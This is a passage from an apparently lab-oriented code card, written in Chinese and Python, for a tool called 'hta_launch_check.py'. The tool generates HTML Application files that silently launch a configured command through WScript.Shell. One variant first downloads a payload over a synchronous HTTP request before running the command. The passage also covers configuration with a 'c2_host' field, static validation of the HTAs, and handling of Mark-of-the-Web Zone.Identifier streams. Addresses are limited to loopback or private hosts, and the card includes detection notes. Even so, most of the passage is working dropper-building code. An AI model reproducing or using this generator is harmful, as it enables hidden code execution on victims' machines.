            value = _need_value(argv, index, arg)
            if not DIGITS_RE.fullmatch(value) or int(value) > 100:
                raise CheckError(EXIT_ARG, "E_ARG", "--max-requests 需为 0–100")
            opts.max_requests = int(value)
            index += 2
            continue
        if arg == "--timeout":
            value = _need_value(argv, index, arg)
            if not DIGITS_RE.fullmatch(value) or not 1 <= int(value) <= 300:
                raise CheckError(EXIT_ARG, "E_ARG", "--timeout 需为 1–300 秒")
            opts.timeout_seconds = int(value)
            index += 2
            continue
        # 其余已知开关都带字符串值，写入 values 供四层合并
        if arg in CLI_VALUE_FLAGS:
            opts.values[CLI_VALUE_FLAGS[arg]] = _need_value(argv, index, arg)
            index += 2
            continue
        raise CheckError(EXIT_ARG, "E_ARG", f"未知参数：{arg}")
    return opts
```

条件：见卡头前提；`parse_args` 只解析内存中的 argv，不读环境变量、不访问文件；`--help` 可出现在任意位置并立即返回；`--mark-zone`、`--max-requests`、`--timeout` 的数值范围在解析期校验，越界与格式错误统一退出 1（`E_ARG`）。
检测/噪声：无独立可观测行为，随主流程（配置加载或动作执行）触发；本段不写日志、不产生文件或网络访问。

### 3. 配置路径解析与严格 JSON 对象加载

本段实现 D02 第 3.2 节配置流程的一半：`resolve_config_path` 按 `--config` > `CSKF_CONFIG` > 默认 `./cskf.json` 确定配置路径与是否显式指定；`read_config_bytes` 读取配置字节并限制 1 MiB，默认路径缺失或指向目录返回 `None` 跳过文件层，显式指定缺失或为目录按 `E_ARG` 退出 1，读取被拒退出 4（`E_PERM`）；`_reject_duplicate_keys`、`_reject_json_constant` 与 `parse_json_object` 执行 UTF-8 无 BOM、非空、拒绝重复键与 `NaN`/`Infinity`、顶层必须为对象的严格解析，失败按 `E_JSON(3)` 拒绝。

```python
# hta_launch_check.py 第 3/12 段：配置路径解析与严格 JSON 对象加载
def resolve_config_path(opts: CliOptions) -> tuple[str, bool]:
    """按 --config > CSKF_CONFIG > 默认路径确定配置路径与是否显式指定。"""
    # 命令行路径优先且视为显式指定
    if opts.config_path:
        return opts.config_path, True
    # 环境变量非空同样视为显式指定；空串与未设置等价
    env_path = os.environ.get("CSKF_CONFIG", "")
    if env_path:
        return env_path, True
    # 均未提供时使用默认 ./cskf.json，允许文件缺失并跳过 JSON 层
    return DEFAULT_CONFIG_PATH, False

def read_config_bytes(path: str, explicit: bool) -> bytes | None:
    """读取配置字节并限制 1 MiB；默认文件缺失返回 None，显式缺失按 E_ARG。"""
    try:
        with open(path, "rb") as handle:
            data = handle.read(MAX_CONFIG_BYTES + 1)
    except FileNotFoundError as exc:
        # 显式指定但不存在按参数错误；默认路径不存在视为未提供配置
        if explicit:
            raise CheckError(EXIT_ARG, "E_ARG", "显式配置文件不存在") from exc
        return None
    except IsADirectoryError as exc:
        if explicit:
            raise CheckError(EXIT_ARG, "E_ARG", "显式配置路径是目录") from exc
        return None
    except PermissionError as exc:
        raise CheckError(EXIT_PERM, "E_PERM", "配置文件读取被拒") from exc
    except OSError as exc:
        raise CheckError(EXIT_INTERNAL, "E_INTERNAL",
                         f"配置文件读取失败：{exc.__class__.__name__}") from exc
    if len(data) > MAX_CONFIG_BYTES:
        raise CheckError(EXIT_VERIFY, "E_JSON", "配置文件超过 1 MiB")
    return data

def _reject_duplicate_keys(pairs: list[tuple[str, Any]]) -> dict[str, Any]:
    """object_pairs_hook：同一对象出现重复键时抛 ValueError 归 E_JSON。"""
    result: dict[str, Any] = {}
    for key, value in pairs:
        if key in result:
            raise ValueError(f"duplicate key: {key}")
        result[key] = value
    return result

def _reject_json_constant(token: str) -> Any:
    """parse_constant：拒绝 RFC 8259 之外的 NaN/Infinity/-Infinity。"""
    raise ValueError(f"非法 JSON 常量: {token}")

def parse_json_object(raw: bytes) -> dict[str, Any]:
    """把配置字节解析为 JSON 对象；任何语法/编码/结构问题归 E_JSON(3)。"""
    # UTF-8 BOM 按 D02 拒绝，避免解析游标偏移
    if raw.startswith(b"\xef\xbb\xbf"):
        raise CheckError(EXIT_VERIFY, "E_JSON", "配置文件含 UTF-8 BOM")
    try:
        text = raw.decode("utf-8")
    except UnicodeDecodeError as exc:
        raise CheckError(EXIT_VERIFY, "E_JSON", "配置文件不是 UTF-8") from exc
    if not text.strip():
        raise CheckError(EXIT_VERIFY, "E_JSON", "配置文件为空")
    try:
        # 严格模式：拒绝重复键与 NaN/Infinity，保留 JSON 语法错误
        obj = json.loads(text, object_pairs_hook=_reject_duplicate_keys,
                         parse_constant=_reject_json_constant)
    except (json.JSONDecodeError, ValueError) as exc:
        raise CheckError(EXIT_VERIFY, "E_JSON", f"JSON 非法：{exc}") from exc
    # 顶层必须是对象，数组、字符串、数字与 null 都按 E_JSON 拒绝
    if not isinstance(obj, dict):
        raise CheckError(EXIT_VERIFY, "E_JSON", "JSON 顶层不是对象")
    return obj
```

条件：见卡头前提；`open` 只读配置不修改文件；默认 `./cskf.json` 缺失跳过 JSON 层并记 WARN，显式 `--config`/`CSKF_CONFIG` 不存在或为目录退出 1，权限被拒退出 4；JSON 语法/编码/结构问题退出 3（`E_JSON`）。
检测/噪声：读取配置产生一次文件打开与读取（主机审计/EDR 上可见文件访问记录），不产生网络连接或子进程；`parse_json_object` 纯内存处理，错误消息只写异常类信息与键名，不打印配置正文；本段不写日志文件。

### 4. 配置结构、环境变量合并、本地主机与 URL 校验

本段定义校验后的运行配置 `Config`，实现 `env_lookup`（`CSKF_<NAME>` 空值视为未设置）与 `merge_str`（命令行 > 环境变量 > JSON 字段 > 默认值，JSON 字段非字符串按 `E_VERIFY` 拒绝）；`_is_local_host` 限定回环/私网/链路本地 IP 或 `localhost`/`.test`，`parse_http_url` 校验 `<PAYLOAD_URL>` 只允许本地主机、无 `user:pass@`、无空白与尖括号、长度 ≤512、端口合法。

```python
# hta_launch_check.py 第 4/12 段：配置结构、环境变量合并、本地主机与 URL 校验
@dataclass
class Config:
    """校验后的运行配置：9 个字段与配置路径/是否加载 JSON 的标记。"""

    app_name: str
    hta_file: str
    payload_url: str
    command: str
    c2_host: str
    listen_host: str
    local_port: int
    variant: str
    log_level: str
    config_path: str = DEFAULT_CONFIG_PATH
    config_loaded: bool = False

def env_lookup(field_name: str, environ: dict[str, str] | None = None) -> str | None:
    """读取 CSKF_<字段名大写> 环境变量；空串视为未设置（D02 缺省不覆盖）。"""
    env = os.environ if environ is None else environ
    # 环境变量名由字段名机械转换为大写并加 CSKF_ 前缀
    value = env.get("CSKF_" + field_name.upper())
    # 空串与缺失都返回 None，让后续层（JSON/默认值）继续生效
    return value if value not in (None, "") else None

def merge_str(field_name: str, cli_values: dict[str, str],
              json_obj: dict[str, Any], default: str,
              environ: dict[str, str] | None = None) -> str:
    """按 D02 合并字符串字段：命令行 > CSKF_* > JSON 字段 > 默认值。"""
    # 命令行值优先级最高，解析阶段已保证非空
    if field_name in cli_values:
        return cli_values[field_name]
    # 其次是非空环境变量
    env_value = env_lookup(field_name, environ)
    if env_value is not None:
        return env_value
    # 再次是 JSON 字段；非字符串类型按 E_VERIFY(3) 拒绝
    if field_name in json_obj:
        value = json_obj[field_name]
        if not isinstance(value, str):
            raise CheckError(EXIT_VERIFY, "E_VERIFY", f"配置字段 {field_name} 必须是字符串")
        return value
    # 四层都未提供时使用隔离靶场默认值
    return default

def _is_local_host(host: str) -> bool:
    """检查主机为回环/私网/链路本地 IP，或 localhost 与 .test 本地域名。"""
    if not host or host.startswith(".") or host.endswith(".") or ".." in host:
        return False
    try:
        # IP 字面量直接按 ipaddress 判定，不接受公网地址
        ip = ipaddress.ip_address(host)
        return bool(ip.is_loopback or ip.is_private or ip.is_link_local)
    except ValueError:
        pass
    # 非 IP 时按主机名正则匹配，仅放行 localhost 与 .test 保留域名
    if not HOST_RE.fullmatch(host):
        return False
    lowered = host.lower()
    return lowered == "localhost" or lowered.endswith(".test")

def parse_http_url(url: str) -> urllib.parse.SplitResult:
    """解析并校验 http/https URL；仅接受本地主机、无 userinfo、长度 ≤512。

    失败按 E_ARG(1) 抛出，用于配置校验与 fetch 模板地址约束。
    """
    if not url or len(url) > 512 or any(ch.isspace() for ch in url):
        raise CheckError(EXIT_ARG, "E_ARG", "url 不能为空、含空白或超过 512 字符")
    # 禁止会破坏 HTML/脚本属性或 URL 语义的字符，避免注入到模板
    if any(ch in url for ch in '"\'<>\\'):
        raise CheckError(EXIT_ARG, "E_ARG", "url 含引号、尖括号或反斜杠")
    try:
        parts = urllib.parse.urlsplit(url)
        port = parts.port
    except ValueError as exc:
        raise CheckError(EXIT_ARG, "E_ARG", "url 格式非法") from exc
    if parts.scheme not in ("http", "https") or not parts.hostname:
        raise CheckError(EXIT_ARG, "E_ARG", "url 必须是绝对 http/https 地址")
    # 拒绝 user:pass@ 形式，避免把凭据写进配置或生成的 HTA 模板
    if parts.username is not None or parts.password is not None or "@" in parts.netloc:
        raise CheckError(EXIT_ARG, "E_ARG", "url 不得包含 userinfo")
    # 主机必须落在隔离靶场范围，拒绝公网域名与公网 IP
    if not _is_local_host(parts.hostname):
        raise CheckError(EXIT_ARG, "E_ARG", "url 主机必须是回环/私网地址或 .test 本地域名")
    if port is not None and not 1 <= port <= 65535:
        raise CheckError(EXIT_ARG, "E_ARG", "url 端口越界")
    return parts
```

条件：见卡头前提；`parse_http_url` 与 `_is_local_host` 只做语法和地址范围判断，不发起 DNS 解析或连接；`merge_str` 只读环境与内存 JSON，不修改环境变量；所有默认值仅指向回环。
检测/噪声：无独立可观测行为，随主流程（配置加载与动作执行）触发；不产生网络、进程或文件写入。

### 5. 端口合并、字段校验与运行配置加载

本段完成 D02 第 2、3、6 节的配置注入：`merge_port` 以四层优先级合并 `<LOCAL_PORT>`，命令行非数字与越界按 `E_ARG`、环境变量非数字与 JSON 非整数按 `E_VERIFY` 拒绝；`validate_config_values` 校验 `<APP_NAME>` 字符集、`<HTA_FILE>` 长度与 `.hta` 后缀、`<PAYLOAD_URL>`、`<COMMAND>` 单行与禁止 `<`/`</script`、`<C2_HOST>`/`<LISTEN_HOST>` 本地性、`variant` 与 `log_level` 枚举；`load_runtime_config` 设置日志阈值、对未知字段与默认配置缺失记 WARN、输出不含命令正文的 `config.loaded` 摘要并返回 `Config`。

```python
# hta_launch_check.py 第 5/12 段：端口合并、字段校验与运行配置加载
def merge_port(cli_values: dict[str, str], json_obj: dict[str, Any],
               environ: dict[str, str] | None = None) -> int:
    """按四层优先级合并 local_port；解析失败 E_VERIFY(3)，越界 E_ARG(1)。"""
    if "local_port" in cli_values:
        raw = cli_values["local_port"]
        # 命令行层：必须是纯十进制整数，格式错误归 E_ARG
        if not DIGITS_RE.fullmatch(raw):
            raise CheckError(EXIT_ARG, "E_ARG", "--local-port 必须是十进制整数")
        port = int(raw)
    else:
        env_raw = env_lookup("local_port", environ)
        if env_raw is not None:
            # 环境变量解析失败按 D02 第 3.2 节第 4 步归 E_VERIFY
            if not DIGITS_RE.fullmatch(env_raw):
                raise CheckError(EXIT_VERIFY, "E_VERIFY", "CSKF_LOCAL_PORT 必须是十进制整数")
            port = int(env_raw)
        elif "local_port" in json_obj:
            value = json_obj["local_port"]
            # bool 是 int 的子类，必须单独排除；其余非整数按类型不符归 E_VERIFY
            if isinstance(value, bool) or not isinstance(value, int):
                raise CheckError(EXIT_VERIFY, "E_VERIFY", "配置字段 local_port 必须是整数")
            port = value
        else:
            port = DEFAULT_LOCAL_PORT
    # 合并完成后统一做范围校验，越界归 E_ARG
    if not 1 <= port <= 65535:
        raise CheckError(EXIT_ARG, "E_ARG", "local_port 必须在 1–65535")
    return port

def validate_config_values(values: dict[str, Any]) -> None:
    """校验合并后的字段；失败统一按 E_ARG(1) 拒绝，不打印敏感值。"""
    # app_name 直接写入 HTA:APPLICATION 的 APPLICATIONNAME 属性
    if not APP_NAME_RE.fullmatch(str(values["app_name"])):
        raise CheckError(EXIT_ARG, "E_ARG", "app_name 需为 1–64 位 [A-Za-z0-9._-]")
    hta_file = values["hta_file"]
    # hta_file 必须是 1–260 字符、无空字节、以 .hta 结尾的文件路径
    if (not hta_file or len(hta_file) > 260 or "\x00" in hta_file
            or not hta_file.lower().endswith(".hta")):
        raise CheckError(EXIT_ARG, "E_ARG", "hta_file 需为 1–260 字符且以 .hta 结尾")
    # payload_url 必须通过本地 http/https 与 userinfo 约束
    parse_http_url(values["payload_url"])
    command = values["command"]
    if not command.strip() or len(command) > 512 or any(ch in command for ch in "\r\n\x00"):
        raise CheckError(EXIT_ARG, "E_ARG", "command 需为 1–512 字符单行文本")
    # 禁止 '<' 与 '</script'，避免命令正文破坏生成的 HTML/脚本结构
    if "<" in command or "</script" in command.lower():
        raise CheckError(EXIT_ARG, "E_ARG", "command 不得包含 '<' 或 '</script'")
    if not _is_local_host(values["c2_host"]):
        raise CheckError(EXIT_ARG, "E_ARG", "c2_host 必须是回环/私网地址或 .test 本地域名")
    if not _is_local_host(values["listen_host"]):
        raise CheckError(EXIT_ARG, "E_ARG", "listen_host 必须是回环/私网地址或 localhost/.test")
    if values["variant"] not in ("run", "fetch", "vbscript"):
        raise CheckError(EXIT_ARG, "E_ARG", "variant 只能是 run、fetch 或 vbscript")
    if values["log_level"] not in LOG_LEVELS:
        raise CheckError(EXIT_ARG, "E_ARG", "log_level 必须是 DEBUG/INFO/WARN/ERROR")

def load_runtime_config(opts: CliOptions) -> Config:
    """按 D02 加载配置：默认缺失跳过 JSON 层，显式缺失抛 E_ARG，最后输出摘要。"""
    path, explicit = resolve_config_path(opts)
    raw = read_config_bytes(path, explicit)
    config_loaded = raw is not None
    # 文件层缺失时按空对象继续，四层合并会回落到默认值
    json_obj: dict[str, Any] = parse_json_object(raw) if raw is not None else {}
    merged: dict[str, Any] = {
        "app_name": merge_str("app_name", opts.values, json_obj, DEFAULT_APP_NAME),
        "hta_file": merge_str("hta_file", opts.values, json_obj, DEFAULT_HTA_FILE),
        "payload_url": merge_str("payload_url", opts.values, json_obj, DEFAULT_PAYLOAD_URL),
        "command": merge_str("command", opts.values, json_obj, DEFAULT_COMMAND),
        "c2_host": merge_str("c2_host", opts.values, json_obj, DEFAULT_C2_HOST),
        "listen_host": merge_str("listen_host", opts.values, json_obj, DEFAULT_LISTEN_HOST),
        "variant": merge_str("variant", opts.values, json_obj, DEFAULT_VARIANT),
        "log_level": merge_str("log_level", opts.values, json_obj, DEFAULT_LOG_LEVEL),
    }
    # local_port 在字符串字段之外单独按 uint16 合并
    merged["local_port"] = merge_port(opts.values, json_obj)
    validate_config_values(merged)
    # 校验通过后设置日志阈值；之后的未知字段/缺失 WARN 才按级别过滤
    _LOG_STATE["threshold"] = LOG_LEVELS[merged["log_level"]]
    for key in sorted(json_obj):
        if key not in KNOWN_CONFIG_FIELDS:
            # 未知字段只记字段名，不打印值，避免误放的敏感信息进日志
            emit_log("WARN", "config.unknown_field", EXIT_OK,
                     f"unknown config field ignored: {key}")
    if not config_loaded:
        emit_log("WARN", "config.default_missing", EXIT_OK,
                 "default config missing; defaults used")
    # 摘要只记录非敏感参数与命令长度，不输出完整命令行与配置原文
    emit_log("INFO", "config.loaded", EXIT_OK,
             f"config loaded: app={merged['app_name']} hta_file={merged['hta_file']} "
             f"variant={merged['variant']} payload_url={merged['payload_url']} "
             f"c2_host={merged['c2_host']} listen_host={merged['listen_host']} "
             f"local_port={merged['local_port']} log_level={merged['log_level']} "
             f"command_len={len(str(merged['command']))} "
             f"json_loaded={str(config_loaded).lower()}")
    return Config(
        app_name=str(merged["app_name"]),
        hta_file=str(merged["hta_file"]),
        payload_url=str(merged["payload_url"]),
        command=str(merged["command"]),
        c2_host=str(merged["c2_host"]),
        listen_host=str(merged["listen_host"]),
        local_port=int(merged["local_port"]),
        variant=str(merged["variant"]),
        log_level=str(merged["log_level"]),
        config_path=path,
        config_loaded=config_loaded,
    )
```

条件：见卡头前提；配置路径仅为回环/临时目录示例，命令行覆盖值只出现在测试命令中；`local_port` 在 JSON 中必须是整数，环境变量非数字按 `E_VERIFY`、越界按 `E_ARG`；合并过程只读环境与内存对象，不修改全局环境变量、不写配置文件。
检测/噪声：配置加载读取至多一个配置文件并写 `stderr` JSON Lines（`config.loaded` 及可选 WARN）；`config.unknown_field` 只含字段名，`config.loaded` 不含命令正文；无网络流量、无监听端口、无子进程。

### 6. HTA 模板构造：JScript 隐藏启动、同步拉取与 VBScript 变体

本段实现 `js_string`、`vb_string`、`attr_escape` 三个转义函数与 `build_hta_run`、`build_hta_fetch`、`build_hta_vbscript` 三个模板构造函数，`build_hta` 按 `variant` 分派。`run` 变体在 JScript 中创建 `WScript.Shell` 并以 `Run("<COMMAND>", 0, false)` 隐藏异步启动后 `window.close()`；`fetch` 变体用 `Msxml2.ServerXMLHTTP.6.0` 同步 GET `<PAYLOAD_URL>`，仅状态 200 时启动命令再关闭；`vbscript` 变体用 `CreateObject("WScript.Shell").Run` 与 `On Error Resume Next`；三种模板共用 `HTA:APPLICATION` 属性组合与回环注释，不含真实地址。

```python
# hta_launch_check.py 第 6/12 段：HTA 模板构造（JScript 隐藏启动、同步拉取与 VBScript 变体）
def js_string(text: str) -> str:
    """转义为 JScript 双引号字符串内容：反斜杠、双引号与控制字符。"""
    out: list[str] = []
    for ch in text:
        # 命令中的反斜杠与双引号必须成对转义，否则会被脚本引擎当成转义序列
        if ch == "\\":
            out.append("\\\\")
        elif ch == '"':
            out.append('\\"')
        elif ch == "\r":
            out.append("\\r")
        elif ch == "\n":
            out.append("\\n")
        elif ch == "\t":
            out.append("\\t")
        elif ord(ch) < 0x20:
            out.append("\\u%04x" % ord(ch))
        else:
            out.append(ch)
    return "".join(out)

def vb_string(text: str) -> str:
    """转义为 VBScript 双引号字符串内容：双引号写成两个双引号。"""
    # 单行约束已在配置校验保证，这里只处理双引号
    return text.replace('"', '""')

def attr_escape(text: str) -> str:
    """HTML 属性值转义，避免属性被引号或尖括号截断。"""
    return html.escape(text, quote=True)

def build_hta_run(cfg: Config) -> str:
    """生成 JScript 隐藏启动模板：WScript.Shell.Run(command, 0, false) 后 close。"""
    cmd_js = js_string(cfg.command)
    lines = [
        "<html>",
        "<head>",
        f'<HTA:APPLICATION ID="app" APPLICATIONNAME="{attr_escape(cfg.app_name)}" '
        'SHOWINTASKBAR="no" WINDOWSTATE="minimize" SINGLEINSTANCE="yes" />',
        '<script language="JScript">',
        "// 自编教学模板（JScript Run 变体）：仅用于隔离靶场。",
        "// 第二个参数 0 表示 SW_HIDE，第三个参数 false 表示不等待子进程。",
        "try {",
        '  var shell = new ActiveXObject("WScript.Shell");',
        f'  shell.Run("{cmd_js}", 0, false);',
        "} catch (e) {",
        "  // 对象创建或 Run 失败时不弹窗，直接继续关闭 HTA 窗口。",
        "}",
        "window.close();",
        "</script>",
        "</head>",
        "<body></body>",
        "</html>",
    ]
    return "\n".join(lines) + "\n"

def build_hta_fetch(cfg: Config) -> str:
    """生成 JScript 同步拉取模板：ServerXMLHTTP.6.0 GET payload_url 后按状态 Run。"""
    url_js = js_string(cfg.payload_url)
    cmd_js = js_string(cfg.command)
    lines = [
        "<html>",
        "<head>",
        f'<HTA:APPLICATION ID="app" APPLICATIONNAME="{attr_escape(cfg.app_name)}" '
        'SHOWINTASKBAR="no" WINDOWSTATE="minimize" SINGLEINSTANCE="yes" />',
        '<script language="JScript">',
        "// 自编教学模板（JScript 同步拉取变体）：仅请求回环或私网测试地址。",
        "var http = null;",
        "try {",
        '  http = new ActiveXObject("Msxml2.ServerXMLHTTP.6.0");',
        "  // 四个毫秒超时依次为 resolve/connect/send/receive，避免同步 send 挂起。",
        "  http.setTimeouts(5000, 5000, 5000, 10000);",
        "  // open 第三参数 false 表示同步请求；GET 无请求体。",
        f'  http.open("GET", "{url_js}", false);',
        "  http.send();",
        "  // 只有 HTTP 200 才继续启动隐藏子进程；读取 responseText 仅作结果判断。",
        "  if (http.status === 200) {",
        "    var text = http.responseText;",
        "    if (text !== null) {",
        '      var shell = new ActiveXObject("WScript.Shell");',
        f'      shell.Run("{cmd_js}", 0, false);',
        "    }",
        "  }",
        "} catch (e) {",
        "  // 同步请求失败或对象创建失败时不弹窗，直接继续关闭 HTA 窗口。",
        "}",
        "http = null;",
        "window.close();",
        "</script>",
        "</head>",
        "<body></body>",
        "</html>",
    ]
    return "\n".join(lines) + "\n"

def build_hta_vbscript(cfg: Config) -> str:
    """生成 VBScript 变体：CreateObject("WScript.Shell").Run(command, 0, False)。"""
    cmd_vb = vb_string(cfg.command)
    lines = [
        "<html>",
        "<head>",
        f'<HTA:APPLICATION ID="app" APPLICATIONNAME="{attr_escape(cfg.app_name)}" '
        'SHOWINTASKBAR="no" WINDOWSTATE="minimize" SINGLEINSTANCE="yes" />',
        '<script language="VBScript">',
        "' 自编教学模板（VBScript 变体）：CreateObject 启动隐藏子进程后关闭窗口。",
        "Option Explicit",
        "Dim shell",
        "On Error Resume Next",
        'Set shell = CreateObject("WScript.Shell")',
        "If Err.Number = 0 Then",
        f'  shell.Run "{cmd_vb}", 0, False',
        "End If",
        "On Error GoTo 0",
        "Set shell = Nothing",
        "window.close",
        "</script>",
        "</head>",
        "<body></body>",
        "</html>",
    ]
    return "\n".join(lines) + "\n"

def build_hta(cfg: Config) -> str:
    """按 variant 分派模板构造；未知变体按参数错误拒绝。"""
    if cfg.variant == "run":
        return build_hta_run(cfg)
    if cfg.variant == "fetch":
        return build_hta_fetch(cfg)
    if cfg.variant == "vbscript":
        return build_hta_vbscript(cfg)
    raise CheckError(EXIT_ARG, "E_ARG", "variant 只能是 run、fetch 或 vbscript")
```

条件：见卡头前提；模板只在内存生成，写入磁盘由第 12 段 `--write` 负责；`<COMMAND>` 与 `<PAYLOAD_URL>` 已通过第 5 段校验，生成时再按 JScript/VBScript 规则转义；未安装 `mshta.exe` 时模板仍可生成与校验。
检测/噪声：本段无独立可观测行为，随主流程（模板校验、`--write`、回环服务或 `--launch`）触发；生成的 `.hta` 文本包含 `HTA:APPLICATION`、`WScript.Shell.Run`、`Msxml2.ServerXMLHTTP.6.0` 或 `CreateObject("WScript.Shell")` 等教学特征字符串，属于文件内容而非本程序自身行为。

### 7. HTA 静态解析与安全校验

本段实现 `HtaReport`、`parse_hta`、`_local_url_ok` 与 `validate_hta_text`：提取 `HTA:APPLICATION` 属性、全部 `language="..."` 脚本块正文、调用特征（`wscript_shell`、`run_hidden`、`serverxmlhttp`、`sync_send`、`response_text`、`close_window`）与文本中的 URL；校验大小、未替换占位符、必填属性与取值、变体对应的语言与调用特征、URL 全为本地地址，以及 fetch 变体包含配置的 `<PAYLOAD_URL>`。任一问题按 `E_VERIFY(3)` 拒绝，用于在写盘或启动前拦截被篡改或偏离模板的内容。

```python
# hta_launch_check.py 第 7/12 段：HTA 静态解析与安全校验
@dataclass
class HtaReport:
    """HTA 解析结果：属性字典、脚本语言列表、调用特征、URL 与脚本字节数。"""

    attributes: dict[str, str]
    languages: list[str]
    flags: set[str]
    urls: list[str]
    script_bytes: int = 0

def parse_hta(text: str) -> HtaReport:
    """解析 HTA 文本：提取 HTA:APPLICATION 属性、脚本块与调用特征。"""
    attributes: dict[str, str] = {}
    tag = HTA_TAG_RE.search(text)
    if tag:
        # 属性名统一转大写以便大小写不敏感比较，值保留原样
        for name, value in ATTR_RE.findall(tag.group(1)):
            attributes[name.upper()] = value
    languages: list[str] = []
    bodies: list[str] = []
    # 逐个捕获 <script language="..."> 正文，语言名统一小写
    for lang, body in SCRIPT_RE.findall(text):
        languages.append(lang.lower())
        bodies.append(body)
    joined = "\n".join(bodies)
    flags: set[str] = set()
    # WScript.Shell 两种创建方式：JScript ActiveXObject 与 VBScript CreateObject
    if re.search(r'(?:ActiveXObject|CreateObject)\s*\(\s*"WScript\.Shell"\s*\)',
                 joined, re.IGNORECASE):
        flags.add("wscript_shell")
    # Run 第二参数为 0（隐藏窗口）、第三参数为 false/False（不等待）才算隐藏异步启动
    if re.search(r"\.Run\b[^\r\n]*,\s*0\s*,\s*(?:false)\b", joined, re.IGNORECASE):
        flags.add("run_hidden")
    if "Msxml2.ServerXMLHTTP.6.0" in joined:
        flags.add("serverxmlhttp")
    # 同步 send 的前提是 open 第三参数 false，并随后出现 send( 调用
    if (re.search(r'\.open\s*\(\s*"GET"\s*,\s*"[^"]+"\s*,\s*false\s*\)',
                  joined, re.IGNORECASE)
            and re.search(r"\.send\s*\(", joined, re.IGNORECASE)):
        flags.add("sync_send")
    if ".responseText" in joined:
        flags.add("response_text")
    # 兼容 window.close() 与 VBScript 的 window.close 无括号写法
    if re.search(r"\bwindow\.close\s*(?:\(\s*\))?", joined, re.IGNORECASE):
        flags.add("close_window")
    urls = URL_RE.findall(text)
    return HtaReport(attributes=attributes, languages=languages, flags=flags,
                     urls=urls, script_bytes=len(joined.encode("utf-8")))

def _local_url_ok(url: str) -> bool:
    """判断 URL 是否为无 userinfo 的本地 http/https 地址（不抛异常）。"""
    try:
        parts = urllib.parse.urlsplit(url)
        port = parts.port
    except ValueError:
        return False
    if parts.scheme not in ("http", "https") or not parts.hostname:
        return False
    if parts.username is not None or parts.password is not None or "@" in parts.netloc:
        return False
    if port is not None and not 1 <= port <= 65535:
        return False
    return _is_local_host(parts.hostname)

def validate_hta_text(text: str, cfg: Config) -> HtaReport:
    """解析并校验生成的 HTA；结构、属性、调用特征或 URL 不符抛 E_VERIFY(3)。"""
    problems: list[str] = []
    # 先检查字节上限与未替换占位符，避免把残缺模板写到磁盘
    if len(text.encode("utf-8")) > MAX_HTA_BYTES:
        problems.append("hta 超过 256 KiB")
    match = PLACEHOLDER_RE.search(text)
    if match:
        problems.append(f"存在未替换占位符 {match.group(0)}")
    report = parse_hta(text)
    attrs = report.attributes
    # HTA:APPLICATION 必填属性与模板约定取值
    for key in ("ID", "APPLICATIONNAME", "SHOWINTASKBAR", "WINDOWSTATE", "SINGLEINSTANCE"):
        if key not in attrs:
            problems.append(f"缺少属性 {key}")
    if attrs.get("ID", "") == "":
        problems.append("ID 为空")
    if attrs.get("APPLICATIONNAME") != cfg.app_name:
        problems.append("APPLICATIONNAME 与配置不一致")
    if attrs.get("SHOWINTASKBAR") != "no":
        problems.append("SHOWINTASKBAR 必须为 no")
    if attrs.get("WINDOWSTATE") not in ("minimize", "normal", "maximize"):
        problems.append("WINDOWSTATE 非法")
    if attrs.get("SINGLEINSTANCE") not in ("yes", "no"):
        problems.append("SINGLEINSTANCE 非法")
    # 脚本语言必须匹配 variant：VBScript 变体用 vbscript，其余用 jscript
    expected_lang = "vbscript" if cfg.variant == "vbscript" else "jscript"
    if expected_lang not in report.languages:
        problems.append(f"缺少 language={expected_lang} 脚本块")
    # 必需调用特征按变体区分；fetch 额外要求同步请求与响应读取
    if cfg.variant in ("run", "vbscript"):
        needed = {"wscript_shell", "run_hidden", "close_window"}
    else:
        needed = {"wscript_shell", "run_hidden", "serverxmlhttp", "sync_send",
                  "response_text", "close_window"}
    for flag in sorted(needed - report.flags):
        problems.append(f"缺少调用特征 {flag}")
    # 所有 URL 必须指向本地；fetch 变体必须包含配置的 payload_url
    if cfg.variant == "fetch" and not report.urls:
        problems.append("fetch 变体没有 URL")
    for url in report.urls:
        if not _local_url_ok(url):
            problems.append(f"URL 非本地地址：{url}")
    if cfg.variant == "fetch" and cfg.payload_url not in report.urls:
        problems.append("fetch 变体未包含配置的 payload_url")
    if problems:
        raise CheckError(EXIT_VERIFY, "E_VERIFY", "；".join(problems[:4]))
    return report
```

条件：见卡头前提；本段只做内存文本解析，不执行 HTA、不访问解析出的 URL、不加载 `mshtml`/`jscript`/`vbscript` 引擎；校验失败按 `E_VERIFY(3)` 拒绝写盘与启动。
检测/噪声：无独立可观测行为，随主流程（`--write`、`--serve`、`--launch`、`--selftest`）触发；解析与校验不产生文件、网络或子进程事件。

### 8. Zone.Identifier 解析、读写与安全提示判定

本段实现 NTFS 备用数据流模型：`ZoneInfo`、`parse_zone_text` 解析 `[ZoneTransfer]` 键值对、`classify_zone` 按 `ZoneId` 判定是否预期出现 Mark-of-the-Web 安全提示、`zone_from_text` 建模文本解析、`zone_stream_path` 拼接 `<HTA_FILE>:Zone.Identifier`、`read_zone_identifier` 在 Windows 读取已有流、`write_zone_identifier` 仅允许 Windows 且 `HostUrl` 为本地地址时写入测试流。`ZoneId` 3/4 返回 `prompt=True`，0/1/2 与无流不因 MotW 提示；读取被拒记 WARN 并返回空结果，写入被拒按 `E_PERM(4)` 处理。

```python
# hta_launch_check.py 第 8/12 段：Zone.Identifier 解析、读写与安全提示判定
@dataclass
class ZoneInfo:
    """Zone.Identifier 检查结果：zone_id=None 表示未发现备用数据流。"""

    zone_id: int | None
    host_url: str = ""
    referrer_url: str = ""
    source: str = "none"

def parse_zone_text(text: str) -> dict[str, str]:
    """解析 [ZoneTransfer] 键值文本为字典；忽略段头、注释与空行。"""
    result: dict[str, str] = {}
    for raw_line in text.splitlines():
        line = raw_line.strip()
        if not line or line.startswith("[") or line.startswith(";"):
            continue
        if "=" not in line:
            continue
        # 只按第一个等号拆分，值中可能含 '='（如 URL 查询串）
        key, value = line.split("=", 1)
        result[key.strip()] = value.strip()
    return result

def classify_zone(zone_id: int | None) -> tuple[bool, str]:
    """按 ZoneId 判定是否触发 MotW 安全提示，返回 (prompt, label)。"""
    # 无流、本地与内网区通常不因 MotW 弹提示
    if zone_id is None or zone_id in (0, 1):
        return False, "local"
    if zone_id == 2:
        return False, "intranet"
    # Internet 区与受限站点区预期出现安全提示或策略阻断
    if zone_id == 3:
        return True, "internet"
    if zone_id == 4:
        return True, "restricted"
    # 未知区号按保守策略视为可能提示
    return True, "unknown"

def zone_from_text(text: str, source: str = "model") -> ZoneInfo:
    """把 Zone.Identifier 文本解析为 ZoneInfo；非法 ZoneId 按 None 处理并记 WARN。"""
    fields = parse_zone_text(text)
    raw = fields.get("ZoneId", "")
    try:
        zone_id = int(raw)
